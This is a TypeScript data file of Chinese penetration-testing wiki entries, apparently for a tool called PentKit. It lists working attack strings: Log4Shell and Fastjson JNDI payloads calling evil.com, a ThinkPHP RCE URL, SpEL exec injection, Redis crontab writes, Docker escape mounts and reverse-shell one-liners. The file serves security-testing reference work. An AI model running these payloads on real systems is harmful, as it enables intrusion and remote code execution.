import { wiki } from "../build";

export const JAVA_ARTICLES = [
  wiki("java-deser", "Java 反序列化 · 基础", "Java 安全", ["反序列化", "ysoserial", "java"], "识别序列化数据与 Gadget 链思路。", [
    { title: "识别", description: "魔术字节 aced0005 / rO0AB。", payloads: ["Hex: aced0005", "Base64: rO0AB", "PentKit Java 反序列化检测"] },
    { title: "Gadget", description: "CommonsCollections 等链。", payloads: ["ysoserial CommonsCollections1", "URLDNS 出网验证", "CC / CB / Spring 链"] },
  ], { chain: ["识别入口", "选择链", "出网验证", "RCE"] }),
  wiki("shiro", "Apache Shiro · 利用", "Java 安全", ["shiro", "rememberme"], "rememberMe 默认密钥与反序列化。", [
    { title: "识别", description: "rememberMe Cookie。", payloads: ["Set-Cookie: rememberMe=deleteMe", "Base64 Cookie 结构"] },
    { title: "密钥", description: "默认 kPH+bIxk5D2deZiIxc/aXA==。", payloads: ["PentKit Shiro 解密/爆破", "常见 100+ 密钥字典"] },
    { title: "利用", description: "RememberMe 反序列化链。", payloads: ["构造恶意 rememberMe Cookie", "配合 Gadget 出网/RCE"] },
  ]),
  wiki("fastjson", "Fastjson · 漏洞利用", "Java 安全", ["fastjson", "jndi", "autotype"], "AutoType 与 JNDI 注入链。", [
    { title: "探测", description: "DNS/LDAP 出网。", payloads: ['{"@type":"java.net.Inet4Address","val":"dnslog.cn"}', '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://x","autoCommit":true}'] },
    { title: "版本绕过", description: "1.2.47/68 等 bypass。", payloads: ["PentKit Fastjson 构造器", "期望类 ExpectClass 链"] },
  ]),
  wiki("log4j", "Log4j2 · JNDI 注入", "Java 安全", ["log4j", "jndi", "cve"], "Log4Shell 原理与绕过 payload。", [
    { title: "基础", description: "${jndi:ldap://...}。", payloads: ["${jndi:ldap://evil.com/a}", "${${::-j}${::-n}${::-d}${::-i}:ldap://evil.com/a}"] },
    { title: "绕过", description: "嵌套与 lookup 变体。", payloads: ["${jndi:dns://}", "${lower:jndi}:ldap://", "PentKit Log4j 生成器"] },
  ]),
  wiki("jackson", "Jackson · 反序列化", "Java 安全", ["jackson", "polymorphic"], "DefaultTyping 与 polymorphic 利用。", [
    { title: "利用链", description: "开启 default typing 时。", payloads: ['["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://x","autoCommit":true}]'] },
  ]),
  wiki("spring", "Spring · 常见漏洞", "Java 安全", ["spring", "spel", "actuator"], "SpEL、Actuator、Cloud Gateway。", [
    { title: "Actuator", description: "未授权端点。", payloads: ["/actuator/env", "/actuator/heapdump", "/actuator/gateway/routes"] },
    { title: "SpEL", description: "表达式注入 RCE。", payloads: ["${T(java.lang.Runtime).getRuntime().exec('id')}", "CVE-2022-22963 Spring Cloud"] },
    { title: "Spring4Shell", description: "数据绑定 RCE（特定版本）。", payloads: ["class.module.classLoader..."] },
  ]),
];

export const MIDDLEWARE_ARTICLES = [
  wiki("struts2", "Struts2 · 漏洞速查", "框架与中间件", ["struts2", "ognl"], "OGNL 表达式注入历史漏洞。", [
    { title: "识别", description: ".action / .do 后缀与 Struts2 指纹。", payloads: ["s2-001 ~ s2-062 对应 payload 查表", "OGNL 表达式 ${7*7}"] },
  ]),
  wiki("thinkphp", "ThinkPHP · 历史 RCE", "框架与中间件", ["thinkphp", "php"], "5.x 路由/invokefunction RCE。", [
    { title: "指纹", description: "ThinkPHP 报错与路径。", payloads: ["/index.php?s=captcha", "X-Powered-By: ThinkPHP"] },
    { title: "利用", description: "已知 CVE payload。", payloads: ["?s=index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1"] },
  ]),
  wiki("weblogic", "WebLogic · 反序列化", "框架与中间件", ["weblogic", "iiop", "t3"], "T3/IIOP 与 XMLDecoder。", [
    { title: "端口", description: "7001 控制台。", payloads: ["CVE-2017-10271 XMLDecoder", "CVE-2020-2551 IIOP", "弱口令 weblogic/oracle"] },
  ]),
  wiki("tomcat", "Tomcat · 漏洞与配置", "框架与中间件", ["tomcat", "ajp"], "AJP 幽灵、PUT 上传、弱口令。", [
    { title: "检查", description: "管理后台与 AJP。", payloads: ["/manager/html 弱口令", "CVE-2020-1938 Ghostcat AJP 8009", "PUT 方法上传"] },
  ]),
  wiki("nginx", "Nginx · 配置漏洞", "框架与中间件", ["nginx", "解析"], "解析漏洞、alias off-by-slash。", [
    { title: "解析", description: "cgi.fix_pathinfo 等组合。", payloads: ["upload.php/x.jpg", "alias ../../../"] },
  ]),
  wiki("php-unserialize", "PHP · 反序列化", "框架与中间件", ["php", "unserialize", "pop"], "POP 链与 phar 触发。", [
    { title: "识别", description: "O: 或 a: 序列化特征。", payloads: ['O:8:"stdClass":0:{}', "base64 解码后 a:2:{...}"] },
    { title: "利用", description: "寻找 __destruct/__wakeup 链。", payloads: ["phpggc 生成 gadget", "phar:// 触发 file_exists", "Laravel / ThinkPHP 已知链"] },
  ]),
];

export const SERVICE_CLOUD_ARTICLES = [
  wiki("redis", "Redis · 未授权与利用", "服务与组件", ["redis", "未授权"], "未授权写 SSH key 或主从 RCE。", [
    { title: "检测", description: "6379 无密码连接。", payloads: ["redis-cli -h target ping", "INFO keyspace"] },
    { title: "利用", description: "写 crontab / ssh。", payloads: [
      "config set dir /var/spool/cron/crontabs/",
      "config set dbfilename root",
      "主从复制 RCE（特定版本）",
    ] },
  ]),
  wiki("mongodb", "MongoDB · 未授权访问", "服务与组件", ["mongodb", "未授权"], "27017 无认证读取数据库。", [
    { title: "检测", description: "连接枚举库表。", payloads: ["mongo --host target", "show dbs / show collections"] },
  ]),
  wiki("elasticsearch", "Elasticsearch · 未授权", "服务与组件", ["elasticsearch", "9200"], "未授权访问与 Groovy 脚本（旧版）。", [
    { title: "检测", description: "9200/_cat/indices。", payloads: ["curl target:9200/_cluster/health", "/_nodes 信息泄露"] },
  ]),
  wiki("smb", "SMB · 共享与枚举", "服务与组件", ["smb", "445", "windows"], "空口令、Guest 与共享枚举。", [
    { title: "枚举", description: "445 端口共享与用户。", payloads: ["enum4linux -a target", "crackmapexec smb target --shares", "smbclient -L //target"] },
    { title: "利用", description: "可写共享与 Pass-the-Hash。", payloads: ["上传 webshell 到 Web 目录共享", "psexec.py user:hash@target"] },
  ]),
  wiki("memcached", "Memcached · 未授权", "服务与组件", ["memcached", "11211"], "11211 无认证读写缓存。", [
    { title: "检测", description: "stats 命令响应。", payloads: ["echo stats | nc target 11211", "nmap -p 11211 --script memcached-info"] },
    { title: "风险", description: "敏感 session/token 泄露。", payloads: ["dump 所有 key", "写入恶意缓存（若业务未校验）"] },
  ]),
  wiki("docker", "Docker · 暴露与逃逸", "云与容器", ["docker", "2375", "容器"], "API 未授权与挂载逃逸。", [
    { title: "API 暴露", description: "2375 未授权。", payloads: ["curl http://target:2375/containers/json", "创建特权容器挂载宿主机"] },
    { title: "逃逸", description: "privileged / docker.sock。", payloads: ["-v /:/mnt --privileged", "-v /var/run/docker.sock:/var/run/docker.sock"] },
  ]),
  wiki("k8s", "Kubernetes · 安全基础", "云与容器", ["k8s", "api", "etcd"], "API Server 未授权与 etcd 泄露。", [
    { title: "检测", description: "6443 API / 10250 kubelet。", payloads: ["kubectl --server=https://target:6443 get pods", "/api/v1/namespaces/default/pods"] },
    { title: "etcd", description: "2379 未授权读 Secret。", payloads: ["etcdctl get / --prefix --keys-only"] },
  ]),
  wiki("cloud-metadata", "云元数据 · 综合", "云与容器", ["aws", "阿里云", "元数据"], "各云厂商 metadata 路径。", [
    { title: "路径", description: "通过 SSRF 访问。", payloads: [
      "AWS: 169.254.169.254/latest/meta-data/iam/security-credentials/",
      "阿里云: 100.100.100.200/latest/meta-data/",
      "GCP: metadata.google.internal/computeMetadata/v1/",
    ] },
  ]),
];

export const INTERNAL_REDTEAM_ARTICLES = [
  wiki("tunnel", "内网穿透 · 隧道代理", "内网渗透", ["隧道", "frp", "nps"], "建立进内网访问通道。", [
    { title: "工具", description: "frp/nps/ew/Neo-reGeorg。", payloads: [
      "frpc.ini 反向代理 Web/RDP",
      "socks 代理进内网",
      "Neo-reGeorg reGeorg 升级版",
    ] },
  ]),
  wiki("lateral", "横向移动 · 基础", "内网渗透", ["横向", "pth", "凭据"], "凭据复用与常见横向手法。", [
    { title: "凭据", description: "密码喷洒与哈希传递。", payloads: ["CrackMapExec / NetExec", "PTH: impacket wmiexec", "Kerberoasting"] },
  ]),
  wiki("ad-basic", "域渗透 · 入门", "内网渗透", ["ad", "域", "kerberos"], "域环境信息收集与攻击路径。", [
    { title: "信息", description: "BloodHound 域拓扑。", payloads: ["PowerView / SharpHound", "ldap 枚举用户组 GPO"] },
    { title: "攻击", description: "Kerberoast / AS-REP。", payloads: ["GetUserSPNs.py", "GetNPUsers.py 无需预认证"] },
  ]),
  wiki("reverse-shell", "反弹 Shell · 速查", "后渗透与红队", ["反弹shell", "nc"], "多平台反弹命令（授权环境）。", [
    { title: "Linux", description: "bash/nc/python。", payloads: [
      "bash -i >& /dev/tcp/IP/PORT 0>&1",
      "nc -e /bin/bash IP PORT",
      "python -c 'import socket,subprocess,os;...'",
    ] },
    { title: "Windows", description: "PowerShell/cmd。", payloads: [
      "powershell IEX DownloadString 反弹",
      "certutil 下载执行",
      "PentKit 反弹 Shell 生成器",
    ] },
  ]),
  wiki("persistence", "权限维持 · 概述", "后渗透与红队", ["持久化", "后门"], "常见维持手法（防御视角也需了解）。", [
    { title: "Linux", description: "cron/ssh key/bashrc。", payloads: ["crontab 定时任务", "authorized_keys 写公钥"] },
    { title: "Windows", description: "计划任务/服务/注册表。", payloads: ["schtasks", "Run 注册表", "服务 DLL 劫持"] },
  ]),
  wiki("evasion", "痕迹清理 · 基础", "后渗透与红队", ["痕迹", "日志"], "操作痕迹与日志意识（合规测试慎用）。", [
    { title: "注意", description: "授权测试通常要求保留日志。", payloads: ["history -c 仅演示环境", "清理 web 日志需授权"] },
  ]),
  wiki("av-bypass-intro", "免杀入门 · 思路", "后渗透与红队", ["免杀", "shellcode"], "特征定位与分离加载概念。", [
    { title: "思路", description: "不展开具体武器化。", payloads: ["定位杀软特征（字符串/行为）", "加壳/混淆/白加黑概念", "分离加载与内存执行概念"], tips: "仅限授权红队研究，禁止用于恶意软件分发。" },
  ]),
];

export const TOOLS_ARTICLES = [
  wiki("tscanplus", "TscanPlus · 使用指南", "工具实战", ["tscanplus", "综合"], "综合渗透平台：信息收集、弱口令、POC。", [
    { title: "安装", description: "GitHub Release。", payloads: ["TideSec/TscanPlus", "macOS 拖入 Applications"] },
    { title: "模块", description: "子域/端口/指纹/POC/弱口令。", payloads: ["导出结果 → PentKit 资产分拣", "Web POC 批量验证"] },
    { title: "联动", description: "与 PentKit 配合。", payloads: ["URL → JsFinder", "SQLi → Payload 构造", "JWT → 审计模块"] },
  ], { references: [{ label: "TscanPlus GitHub", url: "https://github.com/TideSec/TscanPlus" }] }),
  wiki("burp-workflow", "Burp Suite · 工作流", "工具实战", ["burp", "代理"], "Web 测试标准代理流程。", [
    { title: "配置", description: "证书、Scope、扩展。", payloads: ["Proxy 127.0.0.1:8080", "Target Scope 限定", "Repeater/Intruder/Scanner"] },
    { title: "联动", description: "与 PentKit。", payloads: ["Raw → HTTP 解析/cURL", "响应头 → 安全头审计"] },
  ]),
  wiki("nuclei", "Nuclei · POC 扫描", "工具实战", ["nuclei", "poc"], "模板化漏洞验证。", [
    { title: "命令", description: "常用参数。", payloads: ["nuclei -u url -severity critical,high", "nuclei -l urls.txt -c 50", "nuclei -update-templates"] },
  ], { references: [{ label: "Nuclei Docs", url: "https://docs.projectdiscovery.io/tools/nuclei/overview" }] }),
  wiki("sqlmap", "Sqlmap · 自动化注入", "工具实战", ["sqlmap", "sqli"], "检测、枚举、拖库、os-shell。", [
    { title: "基础", description: "单 URL 检测。", payloads: ["sqlmap -u 'http://target.com?id=1' --batch", "sqlmap -r request.txt -p id"] },
    { title: "进阶", description: "枚举与写入。", payloads: ["--dbs --tables --dump", "--os-shell --os-cmd whoami"] },
  ]),
  wiki("msf", "Metasploit · 入门", "工具实战", ["msf", "metasploit"], "模块搜索、利用、会话管理。", [
    { title: "流程", description: "search → use → set → run。", payloads: ["search type:exploit platform:windows", "use exploit/... set RHOSTS run", "sessions -i 1"] },
  ]),
  wiki("yakit", "Yakit · 使用要点", "工具实战", ["yakit", "国产"], "MITM、扫描、反连平台。", [
    { title: "功能", description: "与 Burp 类似 + 国产插件。", payloads: ["MITM 代理", "漏洞扫描插件", "反连服务器"] },
  ]),
  wiki("afrog", "Afrog · POC 扫描", "工具实战", ["afrog", "poc"], "高性能批量 POC。", [
    { title: "用法", description: "单目标与列表。", payloads: ["afrog -t url", "afrog -T urls.txt -o result.html"] },
  ]),
];
